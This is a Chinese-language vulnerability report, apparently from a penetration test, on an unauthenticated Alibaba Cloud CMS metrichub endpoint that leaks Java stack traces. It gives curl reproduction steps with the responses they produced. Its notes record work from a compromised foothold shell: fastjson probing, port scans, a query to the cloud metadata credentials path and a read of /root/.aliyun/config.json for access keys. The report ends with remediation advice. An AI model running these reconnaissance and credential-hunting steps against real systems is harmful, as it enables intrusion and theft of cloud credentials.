# 阿里云 CMS metrichub `/metric/custom/upload` 未鉴权可达 + Java 栈泄露

## 一句话
内网 100.100.192.130:80 / 100.100.109.104:80 经 Tengine 反代同一个 Spring Boot 应用
`cms-metrichub:production:7001`；`/metric/custom/upload` 零凭据可达业务 handler，
畸形 `Authorization` 触发未捕获异常，HTTP **200** + `code:500` 原样外抛完整 Java 栈。

## 前置条件
- 能从内网/云内网段到达目标 80（本例经已控立足点 root shell `curl -m3` 直连）。
- 无需任何账号、Cookie、Token。
- 不需要（也没有）可用的 AK：本漏洞不依赖凭据。

## 复现步骤

### 0) 基线：确认是应用层 404 而不是反代兜底
```bash
curl -sS -i http://<IP>/zzzz
```
```
HTTP/1.1 404 Not Found
Server: Tengine
X-Application-Context: cms-metrichub:production:7001
{"timestamp":...,"status":404,"error":"Not Found","message":"Not Found","path":"/zzzz"}
```
`X-Application-Context` 直接给出应用名与内部端口 7001。

### 1) 进入业务 handler（未鉴权可达）
```bash
curl -sS -X POST http://<IP>/metric/custom/upload \
  -H 'Content-Type: application/json' \
  -H 'x-cms-api-version: 1.0' \
  --data '{"metricList":[]}'
```
```
HTTP/1.1 200
{"code":"400","msg":"Http header 'Authorization' not exist","requestId":"<uuid>"}
```
判据：**200 + 结构化 CMS 错误码 + requestId**，且已逐项索要必需头 —— 该路径已离开 404 进入
metrichub 业务控制器。GET 同路径回 `400 "http body is empty, please see the doc on aliyun cloudmonitor"`。

### 2) 触发栈泄露
```bash
curl -sS -X POST http://<IP>/metric/custom/upload \
  -H 'Content-Type: application/json' \
  -H 'x-cms-api-version: 1.0' \
  -H 'Authorization: acs abc:def' \
  --data '{"metricList":[]}'
```
```
HTTP/1.1 200
{"code":"500","msg":"com.google.common.util.concurrent.UncheckedExecutionException:
 com.aliyun.ak.sdk.excpetion.BusinessException: ...
 at com.aliyun.cms.metrichub.controller.CustomMetricController.putCustomMetric(CustomMetricController.java:68)
 at com.aliyun.cms.metrichub.utils.VerifyUtil.fixV1(VerifyUtil.java:359)
 at com.aliyun.cms.metrichub.auth.AKService.getAKProperties(AKService.java:226)
 at org.eclipse.jetty.server.HttpChannel.handle(HttpChannel.java:317) ..."}
```
泄露物：内部包名/类名/行号、AK 校验调用链结构、Jetty 9.4、Spring Boot 1.5 过滤器世代。

### 3) 多实例确认
对同网段另一 IP 重放步骤 1，回包同形（不同 requestId、同 `X-Application-Context`）即同一应用多实例。

## 判据汇总
| 现象 | 结论 |
|---|---|
| 404 + `X-Application-Context: cms-metrichub:production:7001` | 命中该应用，拿内部端口 |
| 200 + `code:400 Authorization not exist` | 端点未鉴权可达（handler 级） |
| 200 + `code:500` + Java 栈 | 栈泄露成立 |
| 仅 404 / 无 X-Application-Context | 不是该应用或已下线，换 IP |

## 失败时的常见原因（实测负面情报，别重复踩）
- **WAF 前置**：带 `@type` 等 fastjson 探针在 Tengine 前置的阿里云 WAF 就被 punish 页拦截，
  根本没到应用 —— 别把这当成应用层行为，也别因此判断"有反序列化面"。
- **鉴权先于 body 解析**：缺 `x-cms-api-version` → `400 "x-cms-api-version is missing"`；
  带上后任何请求（含畸形 JSON）都先回 `Authorization not exist` ⇒ body 在鉴权之后才解析，
  **无 pre-auth 反序列化/解析器攻击面**。
- **Authorization 矩阵全阴性**：`acs <AK>:<sig>` 只在本机 AK SDK 报
  `invalid character in accessKeyId`；无 `acs ` 前缀 → 403 `accessKeyId is invalid`；
  多冒号/空签名 → 400 `not legal`。多种长度/前缀 + base64 签名均未进入远程 AK 校验成功路径。
- **后端直连不通**：7001/8080/8009/443/9000/8443/8000 全 closed/filtered，只有 80 开放，
  绕不过 WAF 直打 Jetty。
- **无实例 RAM 角色**：`100.100.100.200/latest/meta-data/ram/security-credentials/` → 404，
  `/root/.aliyun/config.json` 里 AK/SK 均为 dummy，拿不到能签名的有效 AK。
- **其余组件面全否**：actuator/env/heapdump/metrics、springdoc 等一律 Spring 404，不要逐条盲打。

## 结论与价值定位
finding 成立（未鉴权可达 + 完整栈泄露），但**写指标必须持有效 AK+Secret 通过 ACS 签名**。
在无可利用凭据的前提下，此端点只有两重价值：
1. 精确指纹（应用名/内部端口/Jetty 9.4/Spring Boot 1.5/AK SDK 版本面）；
2. 错误码 + requestId oracle，可用于探测该服务是否在线、多实例计数、后续 metric 注入打点定位。

## 修复建议
- 关闭 `/metric/custom/upload` 的详细异常外抛，统一返回脱敏错误码（禁止回 Java 栈/类名/行号）。
- 在 Tengine/WAF 侧对该内部服务的异常响应做统一拦截与脱敏；管理端点保持不对外。
- 若为内部服务面，限制仅云监控 agent 来源可访问，AK 校验失败做限流与告警。
